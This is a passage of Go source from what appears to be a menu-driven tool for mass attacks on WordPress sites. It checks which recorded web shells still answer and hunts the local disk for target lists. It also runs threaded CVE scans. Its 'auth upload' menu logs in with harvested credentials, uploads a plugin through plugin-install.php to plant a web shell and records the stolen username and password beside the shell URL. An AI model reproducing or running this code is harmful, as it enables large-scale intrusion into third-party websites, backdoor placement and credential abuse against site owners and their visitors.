		return shellRow{URL: url, Info: truncate(err.Error(), 48)}
	}
	if r.Status != 200 {
		return shellRow{URL: url, Info: fmt.Sprintf("HTTP %d", r.Status)}
	}
	body := strings.TrimSpace(r.Body)
	if body == "" {
		return shellRow{URL: url, Info: "200 but empty body"}
	}
	low := strings.ToLower(body)
	for _, dead := range []string{"not found", "404", "<h1>404", "page not found", "forbidden"} {
		if strings.Contains(low, dead) && len(body) < 400 {
			return shellRow{URL: url, Info: "404 page served"}
		}
	}
	return shellRow{URL: url, Alive: true, Info: truncate(strings.ReplaceAll(body, "\n", " "), 54)}
}

func menuShells(p *prompt) {
	fmt.Printf("\n%s\n", paint(cCyan+cBold, "  [11] SHELLS ONLY"))
	path := filepath.Join(outDir(), "vuln.txt")

	var urls []string
	seen := map[string]bool{}
	scanLines(path, func(l string) {
		if !strings.HasSuffix(l, "\tSHELL") {
			return
		}
		u := strings.TrimSuffix(l, "\tSHELL")
		if u == "" || seen[u] {
			return
		}
		seen[u] = true
		urls = append(urls, u)
	})
	if len(urls) == 0 {
		fmt.Printf("  %s no shells yet — run menu 10 (or 4-8) against a list first\n",
			paint(cYellow, "none:"))
		return
	}

	verify := strings.ToLower(p.ask(fmt.Sprintf("%d shells recorded. verify which still answer? y/n", len(urls)), "y")) != "n"
	only := strings.ToLower(p.ask("show only the working ones? y/n", "y")) != "n"

	rows := make([]shellRow, 0, len(urls))
	if verify {
		fmt.Println()
		sem := make(chan struct{}, 12)
		var mu sync.Mutex
		var wg sync.WaitGroup
		rows = make([]shellRow, len(urls))
		for i, u := range urls {
			wg.Add(1)
			go func(i int, u string) {
				defer wg.Done()
				sem <- struct{}{}
				defer func() { <-sem }()
				r := probeShell(u)
				mu.Lock()
				rows[i] = r
				mu.Unlock()
			}(i, u)
		}
		wg.Wait()
	} else {
		for _, u := range urls {
			rows = append(rows, shellRow{URL: u, Alive: true})
		}
	}

	alive := 0
	for _, r := range rows {
		if r.Alive {
			alive++
		}
	}
	fmt.Println()
	for _, r := range rows {
		if only && !r.Alive {
			continue
		}
		tag, color := "DEAD ", cRed
		if r.Alive {
			tag, color = "SHELL", cGreen
		}
		fmt.Printf("  %s  %-64s %s\n", paint(color, "["+tag+"]"), truncate(r.URL, 64), paint(cDim, r.Info))
	}
	fmt.Printf("\n  %s %d alive of %d recorded\n", paint(cBold+cWhite, "shells:"), alive, len(rows))

	d := outDir()
	live := []string{}
	for _, r := range rows {
		if r.Alive {
			live = append(live, r.URL)
		}
	}
	if len(live) > 0 {
		os.WriteFile(filepath.Join(d, "shells.txt"), []byte(strings.Join(live, "\n")+"\n"), 0o644)
		fmt.Printf("  %s %s/shells.txt (%d working)\n", paint(cDim, "saved →"), d, len(live))
	}
}

// ---------- menu 17: find list files ----------
type listFile struct {
	Path  string
	Lines int
	Mod   time.Time
}

func findListFiles() []listFile {
	homes := []string{}
	if h, err := os.UserHomeDir(); err == nil {
		homes = append(homes, h, filepath.Join(h, "Downloads"), filepath.Join(h, "storage", "downloads"),
			filepath.Join(h, "Desktop"), filepath.Join(h, "Documents"), filepath.Join(h, "lists"))
	}
	homes = append(homes, ".", "/tmp", "/sdcard", "/sdcard/Download")

	out := []listFile{}
	seen := map[string]bool{}
	for _, root := range homes {
		entries, err := os.ReadDir(root)
		if err != nil {
			continue
		}
		for _, e := range entries {
			if e.IsDir() || !strings.HasSuffix(strings.ToLower(e.Name()), ".txt") {
				continue
			}
			full := filepath.Join(root, e.Name())
			abs, _ := filepath.Abs(full)
			if seen[abs] {
				continue
			}
			info, err := e.Info()
			if err != nil || info.Size() < 40 || info.Size() > 200<<20 {
				continue
			}
			// count lines cheaply
			f, err := os.Open(full)
			if err != nil {
				continue
			}
			n := 0
			sc := bufio.NewScanner(f)
			for n < 1000000 && sc.Scan() {
				if strings.TrimSpace(sc.Text()) != "" {
					n++
				}
			}
			f.Close()
			if n < 2 {
				continue
			}
			seen[abs] = true
			out = append(out, listFile{Path: abs, Lines: n, Mod: info.ModTime()})
		}
	}
	sort.Slice(out, func(i, j int) bool { return out[i].Mod.After(out[j].Mod) })
	if len(out) > 25 {
		out = out[:25]
	}
	return out
}

func menuFindLists(p *prompt) string {
	fmt.Printf("\n%s %s\n", paint(cCyan+cBold, "  [17] FIND LISTS"),
		paint(cDim, "(scanning home, Downloads, /sdcard, /tmp…)"))

	files := findListFiles()
	if len(files) == 0 {
		fmt.Println(paint(cRed, "  no .txt lists with 2+ lines found — give the path manually"))
		return ""
	}
	for i, f := range files {
		fmt.Printf("  %s  %-56s %8d lines  %s\n", paint(cGreen+cBold, fmt.Sprintf("%2d)", i+1)),
			truncate(f.Path, 56), f.Lines, paint(cDim, f.Mod.Format("01-02 15:04")))
	}
	pick := p.askInt("number", 1)
	if pick < 1 || pick > len(files) {
		return ""
	}
	chosen := files[pick-1]
	fmt.Printf("  %s %s  %s\n", paint(cDim, "picked:"), chosen.Path,
		paint(cDim, fmt.Sprintf("(%d lines)", chosen.Lines)))

	runNow := strings.ToLower(p.ask("run a mass check on it now? y/n", "n")) == "y"
	if runNow {
		menuMassCheckPath(p, chosen.Path)
	}
	return chosen.Path
}

// menuMassCheckPath runs the mass check on an already chosen file.
func menuMassCheckPath(p *prompt, path string) {
	targets := readTargets(path, "")
	if len(targets) == 0 {
		fmt.Println(paint(cRed, "  empty list"))
		return
	}
	conc := p.askInt("concurrency", 100)
	to := p.askInt("timeout seconds", 8)
	cves := strings.ToLower(p.ask("scan CVEs? y/n", "y")) != "n"
	targets = resumeFilter(p, targets)
	if len(targets) == 0 {
		fmt.Println(paint(cGreen, "  everything in that list was already checked"))
		return
	}
	fmt.Printf("\n  %s %d targets @ %d threads  %s\n\n", paint(cDim, "→ running"), len(targets), conc,
		paint(cDim, "(ctrl-c stops and keeps what it found)"))
	files := openOut()
	ctx, stop := interruptContext()
	defer stop()
	res := runBatch(ctx, targets, conc,
		CheckOptions{Timeout: time.Duration(to) * time.Second, CheckPlugins: true, CheckCVEs: cves},
		func(r CheckResult) { files.record(r); files.flush() }, colorOn)
	files.close()
	summary(res.Stats, res.Done, res.Elapsed)
}

// ---------- menu 18: authenticated plugin upload over a list ----------
// The highest yield path once creds exist: log in with a found password, upload a
// plugin zip through plugin-install.php and call the shell it leaves behind.
func menuAuthUpload(p *prompt) {
	fmt.Printf("\n%s %s\n", paint(cCyan+cBold, "  [18] AUTH UPLOAD"),
		paint(cDim, "(needs url#user@pass lines)"))

	targets := gatherTargets(p)
	if len(targets) == 0 {
		return
	}
	conc := p.askInt("concurrency", 20)
	to := p.askInt("timeout seconds", 20)
	targets = resumeFilter(p, targets)
	if len(targets) == 0 {
		fmt.Println(paint(cGreen, "  everything in that list was already checked"))
		return
	}

	fmt.Printf("\n  %s %d logins @ %d threads\n\n", paint(cDim, "→ firing"), len(targets), conc)
	files := openOut()
	hits, tried := 0, 0
	var mu sync.Mutex
	sem := make(chan struct{}, conc)
	var wg sync.WaitGroup
	ctx, stop := interruptContext()
	defer stop()

	for _, t := range targets {
		wg.Add(1)
		go func(t string) {
			defer wg.Done()
			select {
			case <-ctx.Done():
				return
			case sem <- struct{}{}:
			}
			defer func() { <-sem }()

			login, _, _ := ParseTarget(t)
			if login == "" {
				return
			}
			base := baseURL(login)
			d := time.Duration(to) * time.Second

			// stored creds are ambiguous, so try every plausible split
			var s *Session
			var user, pass string
			for _, c := range ParseTargetCandidates(t) {
				cand := nextSession()
				if WPLogin(ctx, cand, base, c.User, c.Pass, d) {
					s, user, pass = cand, c.User, c.Pass
					break
				}
			}
			if s == nil {
				mu.Lock()
				fmt.Printf("  %s %-44s %s\n", paint(cDim, "[-] nologin"), truncate(base, 44),
					paint(cDim, fmt.Sprintf("%d cred split(s) tried", len(ParseTargetCandidates(t)))))
				mu.Unlock()
				return
			}
			res := UploadShellViaPlugin(ctx, s, base, d)
			mu.Lock()
			tried++
			if res.Success {
				hits++
				fmt.Printf("  %s %-40s %s\n", paint(cGreen, "[+] SHELL"), truncate(base, 40), paint(cCyan, res.ShellURL))
				files.record(CheckResult{URL: base, Target: t, Status: "shell_uploaded",
					ShellURL: res.ShellURL, Username: user, Password: pass})
			} else {
				fmt.Printf("  %s %-40s %s\n", paint(cRed, "[-] noinstall"), truncate(base, 40), paint(cDim, truncate(res.Error, 46)))
			}
			files.flush()
			mu.Unlock()
		}(t)
	}
	wg.Wait()
	files.close()
	fmt.Printf("\n  %s %d logins tried · %d shells\n", paint(cBold+cWhite, "done:"), tried, hits)
}
